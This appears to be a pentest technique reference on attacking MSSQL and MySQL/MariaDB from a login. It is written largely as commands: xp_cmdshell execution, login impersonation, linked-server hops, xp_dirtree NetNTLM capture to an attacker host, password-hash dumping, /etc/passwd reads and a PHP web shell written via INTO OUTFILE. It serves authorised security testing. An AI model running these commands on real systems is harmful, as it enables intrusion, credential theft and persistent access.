---
tool: Database attacks
slug: database-attacks
kind: technique
stages: [pre-compromise]
targets: [windows, linux]
category: MSSQL and MySQL from a login
platforms: [linux, network]
services: [mssql, mysql]
ports: [1433, 3306]
tags: [mssql, mysql, mariadb, xp_cmdshell, linked-servers, command-execution, impersonation, xp_dirtree, openrowset, file-read, enumeration]
attack: [T1190, T1059, T1078]
summary: Once you have a database login, turn it into command execution and credentials. On MSSQL that means xp_cmdshell, impersonation and linked servers; on MySQL/MariaDB, dumping the account hashes and reading or writing files. The database is often the shortest path from a weak credential to a shell.
references:
  - The Hacker Recipes: MSSQL | https://www.thehacker.recipes/infra/protocols/mssql
  - HackTricks pentesting MSSQL | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-mssql-microsoft-sql-server/index.html
---

## When to reach for it

You have a database credential from a config file, a spray or SQL injection, and want more than data. MSSQL runs as a service account (often with `SeImpersonatePrivilege`), so command execution there is a strong foothold. MySQL rarely runs code directly but can read local files and, with `FILE` privilege and a writable web root, drop a shell.

## MSSQL

Connect with impacket — `mssqlclient.py` (`impacket-mssqlclient` on Kali) is the one that is always there on the attack box, so reach for it first. `sqsh` and `sqlcmd` are **not installed by default**: `sqsh` is `apt install sqsh` on Linux, and `sqlcmd` ships only with SSMS / SQL Server (or Microsoft's `mssql-tools` package — `/opt/mssql-tools/bin/sqlcmd` on Linux, `sqlcmd` on a Windows box that has the tools), so don't count on finding it on a plain target. All three take the same target; end each `sqlcmd` / `sqsh` batch with `GO`. A bare username is SQL auth; adding `-windows-auth` or a domain/host uses Windows auth, and a local account is `.\user` or `SERVER\user`:

```bash
mssqlclient.py DOMAIN/user:pass@TARGET -windows-auth   # always present on Kali/Pwnbox
sqsh -S TARGET -U user -P pass -h                       # Linux, if installed (apt install sqsh)
sqlcmd -S TARGET -U user -P pass                        # Windows w/ SSMS or mssql-tools only
```

Enumerate the data first — databases, tables, then dump what looks interesting:

```sql
SELECT name FROM master.dbo.sysdatabases;                 -- list databases
SELECT table_name FROM <db>.INFORMATION_SCHEMA.TABLES;    -- its tables
SELECT * FROM users;                                      -- dump a table
```

Enable and use command execution:

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

Find a login you can impersonate (sysadmin by default can impersonate anyone) or a linked server that may run as sysadmin, then hop:

```sql
SELECT b.name FROM sys.server_permissions a JOIN sys.server_principals b
  ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE';
SELECT srvname, isremote FROM sysservers;                 -- isremote 0 = linked
EXECUTE AS LOGIN = 'sa'; SELECT IS_SRVROLEMEMBER('sysadmin'); -- 1 = you are now sysadmin; REVERT to undo
EXEC ('EXEC xp_cmdshell ''whoami'';') AT [LINKED\SERVER];
```

Read any readable file, and capture the service account's NetNTLM hash by pointing `xp_dirtree` (or `xp_subdirs`) at your Responder / `impacket-smbserver`:

```sql
SELECT * FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS x;  -- file read
EXEC xp_dirtree '\\YOUR_IP\share', 1, 1;                                 -- NetNTLM capture
```

When `xp_cmdshell` is off and you are sysadmin, Ole Automation (`sp_configure 'Ole Automation Procedures', 1` then `sp_OACreate`/`sp_OAMethod`) can write a web shell into a served directory instead.

## MySQL / MariaDB

MariaDB is a MySQL fork on the same port and wire protocol, so the `mysql` client drives both; newer installs also ship a `mariadb` client that is identical to use:

```bash
mysql -h TARGET -u root -p                 # prompts for the password
mysql -h TARGET -u root -pPassword123      # inline — note there is NO space after -p
mariadb -h TARGET -u root -p               # MariaDB's own client, same flags
mysql -h TARGET -u root -p --skip-ssl      # (or --ssl=FALSE) if the TLS handshake is refused
```

Orient yourself, list the schema, then pull the account hashes:

```sql
SELECT version(), user(), @@hostname, @@datadir;  -- '10.x-MariaDB' vs '8.x', who/where you are
SHOW DATABASES;
USE app;  SHOW TABLES;  DESCRIBE users;           -- schema of the interesting database
SELECT * FROM users;                              -- dump a table
SELECT user, host, authentication_string FROM mysql.user;  -- password hashes to crack offline
SHOW GRANTS;                                      -- your privileges: look for FILE, ALL, GRANT OPTION
```

Read a local file and write a web shell into the document root (needs the `FILE` privilege and `secure_file_priv` empty):

```sql
SHOW VARIABLES LIKE 'secure_file_priv';    -- ''=anywhere, NULL=disabled, a path=only under there
SELECT LOAD_FILE('/etc/passwd');
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/s.php';       -- Linux web root
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE 'C:\\xampp\\htdocs\\s.php';  -- Windows/XAMPP (escape the backslashes)
```

Client quirks worth knowing:

- `-e "QUERY"` runs one query and exits (`mysql -h TARGET -u root -pPass -e "SHOW DATABASES;"`); interactively, end a statement with `;`, or `\G` for readable vertical output, and `\q` to quit.
- On a **MariaDB** host you already have a shell on, root usually authenticates through the `unix_socket` plugin, so `sudo mysql` logs in with **no password at all** — a common local privilege escalation when you can run it as root.
- Old MySQL 5.6.x servers carried an auth-bypass (CVE-2012-2122): retrying the *same* valid-user login a few hundred times could be accepted on a comparison bug — worth a scripted loop against a legacy target.

## Workflow

1. Confirm the service and privileges: `mssqlclient.py` then `SELECT IS_SRVROLEMEMBER('sysadmin');`, or enumerate impersonatable logins.
2. On MSSQL, enable `xp_cmdshell` (sysadmin) or impersonate / linked-server your way to it; catch the NetNTLM with `xp_dirtree` if direct exec is blocked.
3. On MySQL, read secrets with `LOAD_FILE` and drop a shell with `INTO OUTFILE` where the web root is writable.
4. Use the foothold or hash to escalate or move on.

## Notes

Enabling `xp_cmdshell`, impersonating logins and writing files all change server state and are logged, so confirm database abuse is in scope, prefer read-only checks first, and record what you enabled or wrote so it can be reverted. In-scope and authorised use only; credentials, hashes and files recovered here are sensitive loot to handle with the rest of the engagement data.
